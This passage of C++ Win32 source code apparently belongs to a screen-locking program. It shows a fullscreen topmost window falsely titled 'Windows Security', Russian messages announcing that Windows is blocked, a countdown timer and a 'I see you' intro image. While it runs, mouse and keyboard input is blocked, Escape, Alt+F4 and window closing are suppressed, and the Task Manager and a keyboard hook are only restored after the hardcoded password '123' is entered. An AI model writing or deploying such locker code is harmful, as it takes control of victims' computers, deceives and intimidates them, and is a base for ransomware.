                IStream* stream = SHCreateMemStream(imgData, imgSize);
                if (stream) {
                    eyeImage = Image::FromStream(stream);
                    stream->Release();
                }
            }
            delete[] imgData;
        }
        break;
    }
    case WM_SIZE: {
        int w = LOWORD(lParam), h = HIWORD(lParam);
        SetWindowPos(hLabel, NULL, 0, h/2 - 200, w, 60, SWP_NOZORDER);
        SetWindowPos(hInfo1, NULL, 0, h/2 - 130, w, 30, SWP_NOZORDER);
        SetWindowPos(hInfo2, NULL, 0, h/2 - 90, w, 30, SWP_NOZORDER);
        SetWindowPos(hTimerLabel, NULL, 0, h/2 + 40, w, 30, SWP_NOZORDER);
        SetWindowPos(hEdit, NULL, w/2 - 200, h/2 + 90, 400, 40, SWP_NOZORDER);
        SetWindowPos(hBtn, NULL, w/2 - 100, h/2 + 150, 200, 50, SWP_NOZORDER);
        break;
    }
    case WM_TIMER: {
        if (wParam == 1 && secondsLeft > 0 && !showIntro) {
            secondsLeft--;
            int h = secondsLeft / 3600, m = (secondsLeft % 3600) / 60, s = secondsLeft % 60;
            wchar_t buf[64];
            swprintf_s(buf, 64, L"Осталось: %02d:%02d:%02d", h, m, s);
            SetWindowTextW(hTimerLabel, buf);
        }
        if (wParam == 2) {
            KillTimer(hwnd, 2);
            SetWindowTextW(hLabel, L"Ваш виндовс был заблокирован !");
        }
        if (wParam == 3) {
            KillTimer(hwnd, 3);
            showIntro = false;
            ShowWindow(hLabel, SW_SHOW);
            ShowWindow(hInfo1, SW_SHOW);
            ShowWindow(hInfo2, SW_SHOW);
            ShowWindow(hTimerLabel, SW_SHOW);
            ShowWindow(hEdit, SW_SHOW);
            ShowWindow(hBtn, SW_SHOW);
            InvalidateRect(hwnd, NULL, TRUE);
        }
        break;
    }
    case WM_CTLCOLORSTATIC: {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkColor(hdc, RGB(10, 15, 25));
        return (LRESULT)hBgBrush;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect;
        GetClientRect(hwnd, &rect);
        
        if (showIntro) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            if (eyeImage) {
                Graphics graphics(hdc);
                int cx = rect.right / 2;
                int cy = rect.bottom / 2;
                int imgW = eyeImage->GetWidth();
                int imgH = eyeImage->GetHeight();
                float scale = 1.0f;
                if (imgW > 600) { scale = 600.0f / imgW; imgW = 600; imgH = (int)(imgH * scale); }
                graphics.DrawImage(eyeImage, cx - imgW/2, cy - imgH/2 - 50, imgW, imgH);
            }
            SetTextColor(hdc, RGB(255, 255, 255));
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontIntro = CreateFontW(50, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
            SelectObject(hdc, hFontIntro);
            const wchar_t* text = L"я тебя вижу";
            rect.top += 150; 
            DrawTextW(hdc, text, -1, &rect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            DeleteObject(hFontIntro);
        } else {
            // Декорации: рисуем сетку и красные линии
            FillRect(hdc, &rect, hBgBrush);
            HPEN hPen = CreatePen(PS_SOLID, 1, RGB(50, 20, 20));
            SelectObject(hdc, hPen);
            for (int i = 0; i < rect.right; i += 50) {
                MoveToEx(hdc, i, 0, NULL); LineTo(hdc, i, rect.bottom);
            }
            for (int i = 0; i < rect.bottom; i += 50) {
                MoveToEx(hdc, 0, i, NULL); LineTo(hdc, rect.right, i);
            }
            DeleteObject(hPen);
            // Рамка
            HPEN hBorder = CreatePen(PS_SOLID, 5, RGB(150, 0, 0));
            SelectObject(hdc, hBorder);
            SelectObject(hdc, GetStockObject(NULL_BRUSH));
            Rectangle(hdc, 10, 10, rect.right - 10, rect.bottom - 10);
            DeleteObject(hBorder);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                ShowCursor(TRUE);
                BlockInput(FALSE);
                EnableTaskManager();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hLabel, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
                SetTimer(hwnd, 2, 500, NULL);
            }
        }
        break;
    }
    case WM_KEYDOWN: {
        if (wParam == VK_ESCAPE) return 0;
        if (wParam == VK_F4 && (GetKeyState(VK_MENU) & 0x8000)) return 0;
        break;
    }
    case WM_CLOSE: {
        if (!unlocked) return 0;
        break;
    }
    case WM_DESTROY: {
        EnableTaskManager();
        UnhookWindowsHookEx(hKeyboardHook);
        if (eyeImage) delete eyeImage;
        GdiplusShutdown(gdiplusToken);
        PostQuitMessage(0);
        break;
    }
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);
    hBgBrush = CreateSolidBrush(RGB(10, 15, 25));
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = hBgBrush;
    wc.lpszClassName = L"LockWindow";
    wc.hCursor = NULL;
    RegisterClassW(&wc);

    hMainWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"LockWindow", L"Windows Security",
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL
    );

    BlockInput(TRUE);
    ShowCursor(FALSE);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
